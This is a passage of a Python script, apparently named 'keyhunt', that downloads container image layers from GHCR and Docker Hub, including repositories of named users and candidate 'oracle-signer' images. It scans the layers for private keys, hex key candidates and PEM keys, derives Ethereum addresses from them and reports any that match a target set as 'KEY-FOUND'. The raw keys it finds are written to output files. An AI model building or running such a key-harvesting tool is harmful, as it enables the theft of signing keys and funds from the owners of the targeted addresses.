    except Exception:
        tagrow["note"] = "non-json manifest"
        return tagrow, layers
    ref_str = "%s/%s:%s" % (host, repo, tag)
    mlist = None
    if isinstance(j, dict) and "manifests" in j:
        children = j.get("manifests") or []
        tagrow["children"] = len(children)
        for ch in children:
            d = ch.get("digest", "")
            plat = ch.get("platform") or {}
            if (plat.get("architecture") == "unknown" and
                    (ch.get("annotations") or {}).get("vnd.docker.reference.type") == "attestation-manifest"):
                continue
            ck = (host, repo, d)
            cj = manifest_cache.get(ck)
            if cj is None:
                cj = get_json(manifest_url(host, repo, d),
                              {"Authorization": "Bearer " + token, "Accept": ACCEPT}, timeout=60)
                manifest_cache[ck] = cj
            if isinstance(cj, dict):
                mlist = [cj]
    elif isinstance(j, dict):
        mlist = [j]
    if mlist:
        for mj in mlist:
            for layer in (mj.get("layers") or []):
                layers.append({"digest": layer.get("digest", ""), "size": int(layer.get("size") or 0),
                               "mediaType": layer.get("mediaType", ""), "ref": ref_str, "host": host,
                               "repo": repo, "path": ""})
            cfg = mj.get("config")
            if isinstance(cfg, dict) and cfg.get("digest"):
                layers.append({"digest": cfg["digest"], "size": int(cfg.get("size") or 0),
                               "mediaType": cfg.get("mediaType", "config"), "ref": ref_str,
                               "host": host, "repo": repo, "path": "CONFIG", "is_config": True})
    else:
        tagrow["note"] = "manifest has neither manifests nor layers"
    tagrow["layers"] = len(layers)
    return tagrow, layers


def main():
    print("HAS_ETH_KEYS=%s WORKERS=%d" % (_HAS_ETH, WORKERS), flush=True)
    # self-test derivation
    st = addr_of("0" * 63 + "1")
    assert st == "0x7e5f4552091a69125d5dfcb7b8c2659029395bdf", st

    blob_queue = []
    seen_blob = {}
    repo_tokens = {}

    def add_layers(layers):
        for l in layers:
            d = l.get("digest") or ""
            if not d:
                continue
            if d in seen_blob:
                seen_blob[d].setdefault("also_refs", set()).add(l["ref"])
                continue
            rec = dict(l)
            rec["also_refs"] = set()
            seen_blob[d] = rec
            blob_queue.append(rec)

    # ---------- Phase 1: GHCR candidate oracle-signer names ----------
    cand_notes = []
    for repo in CANDIDATE_GHCR:
        body = []
        token = get_token("ghcr.io", repo, body_out=body)
        cand_notes.append("ghcr.io/%s token_status=%s body=%s token_ok=%s" %
                          (repo, body[0][0] if body else "?", body[0][1] if body else "", bool(token)))
        if token:
            tl = get_json("https://ghcr.io/v2/%s/tags/list" % repo, {"Authorization": "Bearer " + token})
            tags = tl.get("tags") if isinstance(tl, dict) else None
            if not tags:
                tags = ["latest"]
            for t in tags:
                tr, layers = collect_image("ghcr.io", repo, t, token)
                IMAGE_ROWS.append(tr)
                add_layers(layers)
        else:
            # also try unauthenticated manifest GET to capture status/body
            u = manifest_url("ghcr.io", repo, "latest")
            try:
                r = S.get(u, headers={"Accept": ACCEPT}, timeout=30)
                log_status(u, r.status_code, len(r.content), "manifest anon %s/latest" % repo)
                cand_notes.append("ghcr.io/%s anon_manifest_latest_status=%s body=%s" %
                                  (repo, r.status_code, r.text[:200].replace("\n", " ")))
            except Exception as e:
                cand_notes.append("ghcr.io/%s anon_manifest error %r" % (repo, e))
            IMAGE_ROWS.append({"host": "ghcr.io", "repo": repo, "tag": "(token-403)", "manifest_status": 0,
                               "manifest_digest": "", "content_type": "", "children": 0, "layers": 0,
                               "note": (body[0][1] if body else "token failed")[:200],
                               "manifest_url": u})

    # ---------- Phase 2: Docker Hub candidate names + control ----------
    for repo in ["library/hello-world"] + CANDIDATE_DOCKER:
        body = []
        token = get_token("registry-1.docker.io", repo, body_out=body)
        tl = get_json("https://registry-1.docker.io/v2/%s/tags/list" % repo,
                      {"Authorization": "Bearer " + (token or "")}) if token else None
        tags = tl.get("tags") if isinstance(tl, dict) else None
        if repo == "library/hello-world":
            cand_notes.append("dockerhub CONTROL %s token_status=%s tags_status=%s tags=%s" %
                              (repo, body[0][0] if body else "?", "200" if tags else "non200/none",
                               (tags or [])[:5]))
            if tags:
                tr, layers = collect_image("registry-1.docker.io", repo, "latest", token)
                IMAGE_ROWS.append(tr)
                add_layers(layers)
            continue
        if tags:
            cand_notes.append("dockerhub %s tags=%s" % (repo, tags))
            for t in tags[:20]:
                tr, layers = collect_image("registry-1.docker.io", repo, t, token)
                IMAGE_ROWS.append(tr)
                add_layers(layers)
        else:
            tr, layers = collect_image("registry-1.docker.io", repo, "latest", token)
            IMAGE_ROWS.append(tr)
            cand_notes.append("dockerhub %s token_status=%s tags_list=%s latest_manifest_status=%s body=%s" %
                              (repo, body[0][0] if body else "?", "none", tr["manifest_status"], tr["note"][:150]))
            add_layers(layers)

    # ---------- Phase 3: the 49 existing GitHub Packages ----------
    ordered = sorted(ROSTER, key=lambda r: (0 if r["user"] == "nicolartex" else 1,))
    manifest_cache = {}
    for item in ordered:
        repo = "%s/%s" % (item["user"], item["name"])
        token = get_token("ghcr.io", repo)
        repo_tokens[("ghcr.io", repo)] = token
        if not token:
            IMAGE_ROWS.append({"host": "ghcr.io", "repo": repo, "tag": "(token)", "manifest_status": 0,
                               "manifest_digest": "", "content_type": "", "children": 0, "layers": 0,
                               "note": "token failed", "manifest_url": ""})
            continue
        for t in item["tags"]:
            tr, layers = collect_image("ghcr.io", repo, t, token, manifest_cache=manifest_cache)
            IMAGE_ROWS.append(tr)
            add_layers(layers)

    # tokens for repos used by candidate (docker hub) blobs
    for repo in CANDIDATE_DOCKER:
        repo_tokens[("registry-1.docker.io", repo)] = get_token("registry-1.docker.io", repo)
    repo_tokens[("registry-1.docker.io", "library/hello-world")] = get_token("registry-1.docker.io", "library/hello-world")

    total_declared = sum(b.get("size") or 0 for b in blob_queue)
    print("QUEUE blobs=%d declared_bytes=%d phase_manifest_elapsed=%.0fs" %
          (len(blob_queue), total_declared, time.time() - START), flush=True)

    # ---------- select tasks under cap ----------
    tasks = []
    cum = 0
    for b in blob_queue:
        sz = int(b.get("size") or 0)
        if cum + sz > CAP_BYTES:
            b["_skip"] = True
            continue
        cum += sz
        tasks.append((b, repo_tokens.get((b["host"], b["repo"]))))
    print("TASKS=%d estimated_bytes=%d" % (len(tasks), cum), flush=True)

    # ---------- parallel scan ----------
    results = []
    done = 0
    t0 = time.time()
    deadline = START + TIME_BUDGET_S
    timed_out = 0
    with cf.ProcessPoolExecutor(max_workers=WORKERS) as ex:
        futs = {ex.submit(scan_one, t): t for t in tasks}
        pending = set(futs)
        while pending:
            if time.time() > deadline:
                for f in pending:
                    f.cancel()
                timed_out = len(pending)
                print("TIME_BUDGET_REACHED pending=%d" % len(pending), flush=True)
                break
            done_set, pending = cf.wait(pending, timeout=10, return_when=cf.FIRST_COMPLETED)
            for fut in done_set:
                if fut.cancelled():
                    continue
                b = futs[fut]
                try:
                    res = fut.result()
                except Exception as e:
                    res = {"row": {"digest": b["digest"], "url": "", "ref": b["ref"], "size": b.get("size", 0),
                                   "http": 0, "bytes": 0, "kw": 0, "cand": 0, "pem": 0,
                                   "verdict": "WORKER_ERROR:" + repr(e)[:120]},
                           "cands": [], "kws": {}, "kw_counts": {}, "pems": []}
                res["row"]["also_refs"] = ",".join(sorted(b.get("also_refs") or []))[:1000]
                res["row"]["image_tag"] = b["ref"]
                results.append(res)
                done += 1
                if done % 100 == 0:
                    print("SCANNED %d/%d elapsed=%.0fs" % (done, len(tasks), time.time() - t0), flush=True)
    print("SCAN_DONE %d blobs in %.0fs" % (len(results), time.time() - t0), flush=True)

    # merge scan results in deterministic order (by original queue order)
    by_digest = {r["row"]["digest"]: r for r in results}
    candidates = {}   # hex -> (url, ref, digest, seq)
    kw_hits = []
    kw_total = {k.decode(): 0 for k in KW}
    kw_begin_skipped_total = {}
    pem_map = {}
    blob_rows = []
    blob_verdict = {}
    order = 0
    for b in blob_queue:
        d = b["digest"]
        if b.get("_skip"):
            blob_verdict[d] = "SKIP_CAP"
            blob_rows.append({"digest": d, "url": "", "ref": b["ref"], "size": b.get("size", 0),
                              "http": 0, "bytes": 0, "kw": 0, "cand": 0, "pem": 0, "verdict": "SKIP_CAP",
                              "also_refs": ""})
            continue
        r = by_digest.get(d)
        if not r:
            v = "SKIP_TIME" if timed_out else "MISSING"
            blob_verdict[d] = v
            blob_rows.append({"digest": d, "url": "", "ref": b["ref"], "size": b.get("size", 0),
                              "http": 0, "bytes": 0, "kw": 0, "cand": 0, "pem": 0, "verdict": v,
                              "also_refs": ""})
            continue
        row = r["row"]
        blob_rows.append(row)
        blob_verdict[d] = row["verdict"]
        for kw, ctxs in (r.get("kws") or {}).items():
            for ctx in ctxs:
                if len(kw_hits) < 12000:
                    kw_hits.append({"kw": kw, "ctx": printable(ctx, 1000), "ref": b["ref"],
                                    "url": row["url"], "digest": d})
        for kw, v in (r.get("kw_begin_skipped") or {}).items():
            kw_begin_skipped_total[kw] = kw_begin_skipped_total.get(kw, 0) + v
        for h in r["cands"]:
            if h not in candidates:
                order += 1
                candidates[h] = (row["url"], b["ref"], d, order)
        for kw in r["kw_counts"]:
            kw_total[kw] = kw_total.get(kw, 0) + r["kw_counts"].get(kw, 0)
        for pem in r["pems"]:
            if pem not in pem_map:
                pem_map[pem] = {"pem": pem, "ref": b["ref"], "url": row["url"], "digest": d}

    print("MERGED candidates=%d kw_hits=%d kw_totals=%s pem_unique=%d" %
          (len(candidates), len(kw_hits), kw_total, len(pem_map)), flush=True)

    # ---------- derivation ----------
    deriv_rows = []
    found = []
    n_derived = 0
    n_invalid = 0
    n_alt_matches = 0

    def alt_addr(h):
        # alternate reading of the goal text: keccak(privkey_bytes)[-20:]
        try:
            b = bytes.fromhex(h)
            if _eth_keccak is not None:
                return "0x" + _eth_keccak(b)[-20:].hex()
            return "0x" + keccak256(b)[-20:].hex()
        except Exception:
            return ""

    for h, info in sorted(candidates.items(), key=lambda kv: kv[1][3]):
        if n_derived >= MAX_DERIVE:
            deriv_rows.append([h, "NOT_DERIVED_CAP", "no", "", info[0], info[1]])
            continue
        a = addr_of(h)
        if a is None:
            n_invalid += 1
            deriv_rows.append([h, "INVALID_RANGE", "no", "", info[0], info[1]])
            continue
        n_derived += 1
        aa = alt_addr(h)
        hit_std = a in EXPECTED_SET
        hit_alt = aa in EXPECTED_SET
        if hit_alt and not hit_std:
            n_alt_matches += 1
        match = "YES" if (hit_std or hit_alt) else "no"
        deriv_rows.append([h, a, match, aa, info[0], info[1]])
        if match == "YES":
            found.append((h, a if hit_std else aa, info, "standard" if hit_std else "keccak_privkey"))
    print("DERIVED %d invalid=%d matches=%d alt_matches=%d elapsed=%.0fs" %
          (n_derived, n_invalid, len(found), n_alt_matches, time.time() - START), flush=True)

    # ---------- round-1 candidates (results-139558/candidates.tsv) ----------
    r1_rows = []
    r1_stats = {"fetched_bytes": 0, "total_lines": 0, "already_derived": 0, "not_derived_cap": 0,
                "invalid_range": 0, "derived_now": 0, "invalid_now": 0, "matches": 0, "error": ""}
    r1_text = None
    for u in ["https://raw.githubusercontent.com/fortunaforever007/tkprobe/main/results-139558/candidates.tsv",
              "https://api.github.com/repos/fortunaforever007/tkprobe/contents/results-139558/candidates.tsv?ref=main"]:
        try:
            hdr = {"User-Agent": "keyhunt-139558b-github-actions"}
            if "api.github.com" in u:
                hdr["Accept"] = "application/vnd.github.raw"
            rr = S.get(u, headers=hdr, timeout=120)
            log_status(u, rr.status_code, len(rr.content), "round1 candidates fetch")
            if rr.status_code == 200 and len(rr.content) > 1000:
                r1_text = rr.text
                r1_stats["fetched_bytes"] = len(rr.content)
                break
        except Exception as e:
            r1_stats["error"] = repr(e)[:150]
    if r1_text:
        seen_r1 = set()
        for ln in r1_text.splitlines():
            parts = ln.split("\t")
            if len(parts) < 5 or parts[0] == "candidate_hex":
                continue
            hx = parts[0].strip().lower()
            if len(hx) != 64 or hx in seen_r1:
                continue
            seen_r1.add(hx)
            dv, url, tag = parts[1], parts[3], parts[4]
            r1_stats["total_lines"] += 1
            if dv == "NOT_DERIVED_CAP":
                r1_stats["not_derived_cap"] += 1
              # derive now
                a = addr_of(hx)
                if a is None:
                    r1_stats["invalid_now"] += 1
                    r1_rows.append([hx, "INVALID_RANGE", "no", "", url, tag, "round1_NOT_DERIVED"])
                    continue
                r1_stats["derived_now"] += 1
                aa = alt_addr(hx)
                hit_std = a in EXPECTED_SET
                hit_alt = aa in EXPECTED_SET
                match = "YES" if (hit_std or hit_alt) else "no"
                r1_rows.append([hx, a, match, aa, url, tag, "round1_NOT_DERIVED"])
                if match == "YES":
                    r1_stats["matches"] += 1
                    found.append((hx, a if hit_std else aa, (url, tag, "", 0),
                                  "round1_standard" if hit_std else "round1_keccak_privkey"))
            elif dv == "INVALID_RANGE":
                r1_stats["invalid_range"] += 1
                r1_rows.append([hx, dv, "no", "", url, tag, "round1_INVALID_RANGE"])
            else:
                r1_stats["already_derived"] += 1
                match = "YES" if dv in EXPECTED_SET else "no"
                if match == "YES":
                    r1_stats["matches"] += 1
                    found.append((hx, dv, (url, tag, "", 0), "round1_already"))
                r1_rows.append([hx, dv, match, "", url, tag, "round1_already"])
    print("ROUND1 candidates: %s elapsed=%.0fs" % (json.dumps(r1_stats), time.time() - START), flush=True)

    # ---------- PEM parsing ----------
    pem_rows = []
    CRYPTO_OK = False
    SSHK_OK = False
    try:
        from cryptography.hazmat.primitives.serialization import load_pem_private_key, load_ssh_private_key
        from cryptography.hazmat.primitives.asymmetric import ec, rsa
        CRYPTO_OK = True
        SSHK_OK = True
    except Exception:
        pass
    for pem, info in pem_map.items():
        ptype = "unknown"
        curve = ""
        h = ""
        a = ""
        match = "no"
        err = ""
        if CRYPTO_OK:
            k = None
            try:
                k = load_pem_private_key(pem.encode("latin-1"), password=None)
            except Exception as e1:
                if SSHK_OK:
                    try:
                        k = load_ssh_private_key(pem.encode("latin-1"), password=None)
                    except Exception as e2:
                        err = repr(e1)[:80] + " / ssh:" + repr(e2)[:80]
                else:
                    err = repr(e1)[:120]
            if k is not None:
                ptype = type(k).__name__
                try:
                    if isinstance(k, ec.EllipticCurvePrivateKey):
                        curve = k.curve.name
                        val = k.private_numbers().private_value
                        h = "%064x" % val
                        a = addr_of(h) or ""
                        if a in EXPECTED_SET:
                            match = "YES"
                            found.append((h, a, (info["url"], info["ref"], info["digest"], 0), "pem_ec"))
                    elif isinstance(k, rsa.RSAPrivateKey):
                        curve = "rsa%d" % k.key_size
                except Exception as e3:
                    err = (err + " / " + repr(e3))[:160]
        pem_rows.append([ptype, curve, h, a, match, info["ref"], info["url"], err])
    print("PEM parsed=%d crypto=%s matches=%d" % (len(pem_rows), CRYPTO_OK, sum(1 for r in pem_rows if r[4] == "YES")), flush=True)

    keyfound_lines = []
    for h, a, info, mech in found:
        keyfound_lines.append("KEY-FOUND | 0x%s | SOURCE=%s (%s) | DERIVED=%s | MECH=%s" %
                              (h, info[0], info[1], a, mech))

    # ---------- outputs ----------
    with open(os.path.join(OUT, "status.tsv"), "w") as f:
        f.write("http\tbytes\tnote\turl\n")
        for r in STATUS_ROWS:
            f.write(r + "\n")
    with open(os.path.join(OUT, "images.tsv"), "w") as f:
        f.write("host\trepo\ttag\tmanifest_status\tmanifest_digest\tcontent_type\tchildren\tlayers\tnote\tmanifest_url\n")
        for r in IMAGE_ROWS:
            f.write("\t".join(str(r.get(k, "")) for k in
                              ["host", "repo", "tag", "manifest_status", "manifest_digest", "content_type",
                               "children", "layers", "note", "manifest_url"]) + "\n")
    with open(os.path.join(OUT, "layers.tsv"), "w") as f:
        f.write("image_tag\tlayer_digest\tmedia_type\tsize\tverdict\tblob_url\talso_refs\n")
        for b in blob_queue:
            f.write("\t".join([b["ref"], b["digest"], b.get("mediaType", ""), str(b.get("size") or 0),
                               blob_verdict.get(b["digest"], ""), b.get("blob_url", ""),
                               ",".join(sorted(b.get("also_refs") or []))[:400]]) + "\n")
    with open(os.path.join(OUT, "blobs.tsv"), "w") as f:
        f.write("digest\turl\tref\tsize\thttp\tbytes\tkw\tcand\tpem\tverdict\talso_refs\n")
        for r in blob_rows:
            f.write("\t".join(str(r.get(k, "")) for k in
                              ["digest", "url", "ref", "size", "http", "bytes", "kw", "cand", "pem",
                               "verdict", "also_refs"]) + "\n")
    with open(os.path.join(OUT, "candidates.tsv"), "w") as f:
        f.write("candidate_hex\tderived_address\tmatch\talt_keccak_privkey_address\tlayer_url\timage_tag\n")
        for r in deriv_rows:
            f.write("\t".join(r) + "\n")
    with open(os.path.join(OUT, "round1_derived.tsv"), "w") as f:
        f.write("candidate_hex\tderived_address\tmatch\talt_keccak_privkey_address\tlayer_url\timage_tag\tclass\n")
        for r in r1_rows:
            f.write("\t".join(r) + "\n")
    with open(os.path.join(OUT, "keyhits.tsv"), "w") as f:
        f.write("keyword\timage_tag\tlayer_url\tcontext\n")
        for h in kw_hits:
            f.write("%s\t%s\t%s\t%s\n" % (h["kw"], h["ref"], h["url"], h["ctx"]))
    with open(os.path.join(OUT, "pems.tsv"), "w") as f:
        f.write("pem_type\tcurve\tprivkey_hex\tderived_address\tmatch\timage_tag\tlayer_url\terror\n")
        for r in pem_rows:
            f.write("\t".join(r) + "\n")
    with open(os.path.join(OUT, "pems_raw.txt"), "w") as f:
        for pem, info in pem_map.items():
            f.write("=== ref=%s url=%s ===\n%s\n" % (info["ref"], info["url"], pem))
    with open(os.path.join(OUT, "keyfound.txt"), "w") as f:
        for ln in keyfound_lines:
            f.write(ln + "\n")

    per_ref = {}
    for b in blob_queue:
        rr = per_ref.setdefault(b["ref"], {"layers": 0, "verdicts": set()})
        rr["layers"] += 1
        rr["verdicts"].add(blob_verdict.get(b["digest"], ""))
    with open(os.path.join(OUT, "summary.txt"), "w") as f:
        f.write("INTENT 139558 round2 container image layer probe\n")
        f.write("elapsed_s=%.0f blobs_total=%d tasks=%d estimated_bytes=%d cap=%d\n" %
                (time.time() - START, len(blob_queue), len(tasks), cum, CAP_BYTES))
        f.write("has_eth_keys=%s scan_workers=%d timed_out_pending=%d\n" % (_HAS_ETH, WORKERS, timed_out))
        f.write("candidates_total=%d derived=%d invalid=%d matches=%d alt_privkey_matches=%d\n" %
                (len(candidates), n_derived, n_invalid, len(found), n_alt_matches))
        f.write("KW_BEGIN_SKIPPED: %s\n" % json.dumps(kw_begin_skipped_total))
        f.write("ROUND1: %s\n" % json.dumps(r1_stats))
        f.write("ROUND1 rows: %d (see round1_derived.tsv)\n" % len(r1_rows))
        f.write("KEYWORD TOTALS: %s\n" % json.dumps(kw_total))
        f.write("PEM unique=%d parsed=%d crypto_lib=%s\n" % (len(pem_map), len(pem_rows), CRYPTO_OK))
        f.write("KEY-FOUND COUNT: %d\n" % len(keyfound_lines))
        for ln in keyfound_lines:
            f.write(ln + "\n")
        f.write("\n--- candidate notes ---\n")
        for c in cand_notes:
            f.write(c + "\n")
        f.write("\n--- candidate oracle-signer images ---\n")
        for r in IMAGE_ROWS:
            if r["repo"] in CANDIDATE_GHCR or r["repo"] in CANDIDATE_DOCKER:
                f.write("%s/%s:%s manifest_status=%s content_type=%s note=%s layers=%s\n" %
                        (r["host"], r["repo"], r["tag"], r["manifest_status"], r["content_type"], r["note"], r["layers"]))
        f.write("\n--- keyword hit refs ---\n")
        for hn in kw_hits[:2000]:
            f.write("%s @ %s :: %s\n" % (hn["kw"], hn["ref"], hn["ctx"][:300]))
        f.write("\n--- per image:tag summary ---\n")
        for r in IMAGE_ROWS:
            if not r.get("manifest_url"):
                continue
            ref = "%s/%s:%s" % (r["host"], r["repo"], r["tag"])
            p = per_ref.get(ref)
            if p:
                f.write("%s manifest_status=%s digest=%s layers=%d verdicts=%s\n" %
                        (ref, r["manifest_status"], r["manifest_digest"], p["layers"],
                         ",".join(sorted(x for x in p["verdicts"] if x))))
            else:
                f.write("%s manifest_status=%s note=%s\n" % (ref, r["manifest_status"], r["note"]))
        f.write("\ndone\n")

    print(open(os.path.join(OUT, "summary.txt")).read()[:4000], flush=True)
    print("DONE", flush=True)


if __name__ == "__main__":
    main()
